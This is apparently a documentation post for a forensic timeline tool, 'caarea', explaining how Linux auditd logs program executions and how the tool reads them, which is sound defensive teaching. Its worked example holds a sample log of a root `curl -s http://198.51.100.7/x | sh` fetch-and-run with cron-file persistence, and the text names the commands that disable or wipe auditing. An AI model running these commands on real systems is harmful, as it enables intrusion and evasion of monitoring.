---
layout: post
title: "auditd: every execve with its arguments"
date: 2026-12-20 10:00:00 +0100
category: artifacts
section: execution
order: 300
lang: en
ref: linux-auditd-execve
tags: [linux, auditd, execution, artifacts]
description: "How the Linux audit log records program executions: the SYSCALL, EXECVE, CWD and PROCTITLE records of one event, auid against uid, hex-encoded arguments, the rule that has to exist, and how caarea reads it."
comments: true
---

The Linux audit subsystem writes a record when a process makes a system call that a rule asks to log. With a rule on `execve`, every program start is logged with its full argument list. It answers one question: **which program ran, with which arguments, started by which login user, at which millisecond**. No other standard Linux source gives all four.

## Where it lives

| What | Path |
|------|------|
| Log | `/var/log/audit/audit.log`, rotated as `audit.log.1`, `audit.log.2`... |
| Rules | `/etc/audit/rules.d/*.rules`, compiled into `/etc/audit/audit.rules` |
| Daemon configuration | `/etc/audit/auditd.conf` |

The `auditd` daemon has to be installed and running. On RHEL and its derivatives it is part of the default installation. On Debian and Ubuntu it is the package `auditd`, not installed by default.

A running daemon is not enough. Executions are logged only when a rule asks for them:

```
-a always,exit -F arch=b64 -S execve -k exec
-a always,exit -F arch=b32 -S execve -k exec
```

Without these rules the log has logins, `sudo` commands and service starts, and no `EXECVE` records. Check the rules first (`auditctl -l` on a live host, the rules files in an image).

## What it records

One execution is one event made of several records. All records of the event share the identifier `msg=audit(1796247851.412:8841)`: epoch seconds, milliseconds, and a serial number.

| Record | Fields that matter |
|--------|--------------------|
| `SYSCALL` | `syscall` (59 is `execve` on x86_64), `success`, `pid`, `ppid`, `auid`, `uid`, `euid`, `tty`, `ses`, `comm`, `exe`, `key` |
| `EXECVE` | `argc` and the arguments `a0`, `a1`, `a2`... |
| `CWD` | `cwd`: the working directory |
| `PATH` | One per file involved: the program, the interpreter |
| `PROCTITLE` | `proctitle`: the command line in hexadecimal, arguments separated by a zero byte, cut at 128 bytes |

Three details change how you read it:

- **`auid` against `uid`.** `auid` is the login uid. It is set when the user logs in and every process of that session inherits it. `sudo` and `su` do not change it. `uid` and `euid` are the identity the process runs with. `auid=1001 uid=0` means: the user 1001 logged in and is now running this as root. `auid=4294967295` means there is no login session: a daemon, a cron job, a service.
- **Hex-encoded arguments.** An argument is written between quotes when it is plain text (`a1="-c"`). When it contains a space or a special character it is written in hexadecimal without quotes (`a2=6375726C...`). A very long argument is split as `a2[0]`, `a2[1]`...
- **The time is an epoch.** It does not depend on the time zone of the host. Converted, it is UTC.

Two variants of the format:

- A line may start with `node=<host> ` before `type=`. That happens when `name_format` is set in `auditd.conf` or the log comes from a central collector.
- With `log_format = ENRICHED` each record ends with the names resolved in capitals: `AUID="alice" UID="root" SYSCALL=execve`.

`sudo` writes one more record, `USER_CMD`, with the working directory and the command it was asked to run. It exists without any `execve` rule.

## What you can state and what you cannot

You can state:

- The program in `exe` was started at that time with those arguments, by that process (`pid`), child of `ppid`.
- Which login session is behind it (`auid`, `ses`), also after `sudo` or `su`.
- That an attempt failed: `success=no`.

You cannot state:

- Anything about periods without the rule, or with the daemon stopped.
- What the program did afterwards. That needs other rules (files, network).
- What a script did inside its interpreter. `python3 x.py` is one `execve`; what the script computes is not logged.

Retention is set in `auditd.conf`: `max_log_file` (size of each file) and `num_logs` (how many files are kept). With `execve` rules a busy server can fill them in hours or days.

What an attacker with root does: `auditctl -e 0` disables auditing, `auditctl -D` deletes the rules, `systemctl stop auditd` stops the daemon, or the log file is edited or deleted. A configuration with `-e 2` locks the rules until the next reboot.

## A worked example

Two events from `/var/log/audit/audit.log` on `web01`:

```
type=USER_CMD msg=audit(1796247790.118:8830): pid=2099 uid=1001 auid=1001 ses=14 msg='cwd="/home/alice" cmd=2F7573722F62696E2F746565202F6574632F63726F6E2E642F6261636B7570 exe="/usr/bin/sudo" terminal=pts/0 res=success'
type=SYSCALL msg=audit(1796247851.412:8841): arch=c000003e syscall=59 success=yes exit=0 a0=55d0c8a3f2e0 a1=55d0c8a41b10 a2=55d0c8a3d9a0 a3=8 items=2 ppid=2101 pid=2188 auid=1001 uid=0 gid=0 euid=0 suid=0 fsuid=0 egid=0 sgid=0 fsgid=0 tty=pts0 ses=14 comm="bash" exe="/usr/bin/bash" key="exec"
type=EXECVE msg=audit(1796247851.412:8841): argc=3 a0="bash" a1="-c" a2=6375726C202D7320687474703A2F2F3139382E35312E3130302E372F78207C207368
type=CWD msg=audit(1796247851.412:8841): cwd="/root"
type=PROCTITLE msg=audit(1796247851.412:8841): proctitle=62617368002D63006375726C202D7320687474703A2F2F3139382E35312E3130302E372F78207C207368
```

The rows caarea writes:

```csv
"2026-12-02T21:43:10.118000Z","web01","linux:audit:user_cmd",0,"live","1001","","/usr/bin/tee","sudo/pam","1001","",2099,"/usr/bin/tee /etc/cron.d/backup (CWD: /home/alice)","var/log/audit/audit.log",,,,,
"2026-12-02T21:44:11.412000Z","web01","linux:audit:execve",0,"live","1001","","/usr/bin/bash","PID: 2101","1001","",2188,"bash -c curl -s http://198.51.100.7/x | sh (CWD: /root)","var/log/audit/audit.log",,,,,
```

How to read them:

- The four records with serial `8841` became one row. The time is `1796247851.412` in UTC.
- `a2` was hexadecimal because it has spaces. Decoded it is `curl -s http://198.51.100.7/x | sh`. The row joins the arguments with spaces, so the limits between arguments are only in the raw record.
- Both user columns say `1001`: caarea writes the login user (`auid`). The record says `uid=0`, so this ran as root. The row does not carry `uid`; read it in the log.
- `processname` is `exe`, the real path of the binary. `parentprocessname` is the parent PID. When the row of that PID is in the timeline, caarea adds its name.
- The `user_cmd` row is what `sudo` was asked to run, with the command decoded from hexadecimal.

## How caarea reads it

caarea reads `audit.log` and its rotated copies (`audit.log.1`, also compressed with gzip, xz or bzip2), with or without the `node=` prefix. It groups `SYSCALL`, `EXECVE`, `CWD` and `PROCTITLE` by event identifier and writes one row per `execve` or `execveat` call. The command line is the `EXECVE` arguments; if the event has none, the decoded `PROCTITLE`; if it has neither, `exe`. A failed call ends in `(FAILED)`.

The user is the name in `AUID=` when the log is enriched, else the number in `auid`. When `auid` is unset, it is `UID=` or `uid`.

| `artifact` | Source record |
|------------|---------------|
| `linux:audit:execve` | `SYSCALL` + `EXECVE` + `CWD` + `PROCTITLE` |
| `linux:audit:user_cmd` | `USER_CMD` (sudo) |
| `linux:audit:service_start`, `linux:audit:service_stop` | `SERVICE_START`, `SERVICE_STOP` (systemd units) |
| `linux:audit:session_start`, `linux:audit:session_end` | `USER_START`, `USER_END` |
| `linux:audit:abend` | `ANOM_ABEND` (process ended by a signal) |
| `linux:audit:avc_denied` | `AVC` (SELinux denied an execution) |

When `auditd` is not running and the systemd journal received the audit records, caarea reads them from the journal and writes the same rows.

```bash
caarea -d <folder> -o timeline.csv
```

The rest of the sources and options are in [caarea: what ran on that machine](/en/tools/caarea-execution/).

## Quick reference

| | |
|---|---|
| **Location** | `/var/log/audit/audit.log*` |
| **Needs** | `auditd` running and the rule `-a always,exit -F arch=b64 -S execve` |
| **Answers** | Program, arguments, PID, parent PID, login user, working directory |
| **Time** | Epoch with milliseconds; UTC |
| **Event id** | `msg=audit(<epoch>.<ms>:<serial>)`, shared by all records of one event |
| **`auid`** | Login user, unchanged by `sudo` and `su`; `4294967295` = no login session |
| **Retention** | `max_log_file` × `num_logs` in `auditd.conf` |
| **caarea `artifact`** | `linux:audit:execve`, `linux:audit:user_cmd` and the others in the table above |
